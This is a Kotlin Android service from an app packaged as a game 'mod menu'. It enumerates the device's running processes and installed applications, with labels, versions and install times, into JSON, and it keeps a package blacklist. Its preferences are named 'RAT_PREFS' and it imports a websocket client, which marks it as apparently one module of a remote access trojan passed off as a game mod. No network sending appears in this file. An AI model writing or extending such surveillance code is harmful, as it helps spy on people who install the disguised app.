package com.ff.modmenu.pro.services

import android.app.ActivityManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.ApplicationInfo
import android.content.pm.PackageManager
import android.os.IBinder
import com.ff.modmenu.pro.WsClient
import org.json.JSONArray
import org.json.JSONObject

class AppManagerService : Service() {

    companion object {
        fun getRunningApps(context: Context): String {
            return try {
                val am = context.getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager
                val processes = am.runningAppProcesses ?: emptyList()
                val arr = JSONArray()
                for (proc in processes) {
                    val obj = JSONObject()
                    obj.put("pid", proc.pid)
                    obj.put("name", proc.processName)
                    obj.put("importance", proc.importance)
                    // Try to get readable label
                    try {
                        val pkgName = proc.pkgList?.firstOrNull() ?: proc.processName
                        val pm = context.packageManager
                        val ai = pm.getApplicationInfo(pkgName, 0)
                        obj.put("label", pm.getApplicationLabel(ai).toString())
                        obj.put("package", pkgName)
                    } catch (e: Exception) {
                        obj.put("label", proc.processName)
                        obj.put("package", proc.processName)
                    }
                    arr.put(obj)
                }
                arr.toString()
            } catch (e: Exception) {
                "ERROR:${e.message}"
            }
        }

        fun getInstalledApps(context: Context): String {
            return try {
                val pm = context.packageManager
                val apps = pm.getInstalledApplications(PackageManager.GET_META_DATA)
                val arr = JSONArray()
                for (app in apps) {
                    val obj = JSONObject()
                    obj.put("package", app.packageName)
                    obj.put("label", pm.getApplicationLabel(app).toString())
                    obj.put("system", (app.flags and ApplicationInfo.FLAG_SYSTEM) != 0)
                    try {
                        val pi = pm.getPackageInfo(app.packageName, 0)
                        obj.put("version", pi.versionName ?: "?")
                        obj.put("installed", pi.firstInstallTime)
                        obj.put("updated", pi.lastUpdateTime)
                    } catch (e: Exception) { /* skip */ }
                    arr.put(obj)
                }
                arr.toString()
            } catch (e: Exception) {
                "ERROR:${e.message}"
            }
        }

        fun addBlacklist(context: Context, pkg: String) {
            val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
            val set = prefs.getStringSet("BLACKLIST_PKGS", mutableSetOf())?.toMutableSet() ?: mutableSetOf()
            set.add(pkg)
            prefs.edit().putStringSet("BLACKLIST_PKGS", set).apply()
        }

        fun removeBlacklist(context: Context, pkg: String) {
            val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
            val set = prefs.getStringSet("BLACKLIST_PKGS", mutableSetOf())?.toMutableSet() ?: mutableSetOf()
            set.remove(pkg)
            prefs.edit().putStringSet("BLACKLIST_PKGS", set).apply()
        }

        fun getBlacklist(context: Context): String {
            val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
            val set = prefs.getStringSet("BLACKLIST_PKGS", emptySet()) ?: emptySet()
            return JSONArray(set.toList()).toString()
        }
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
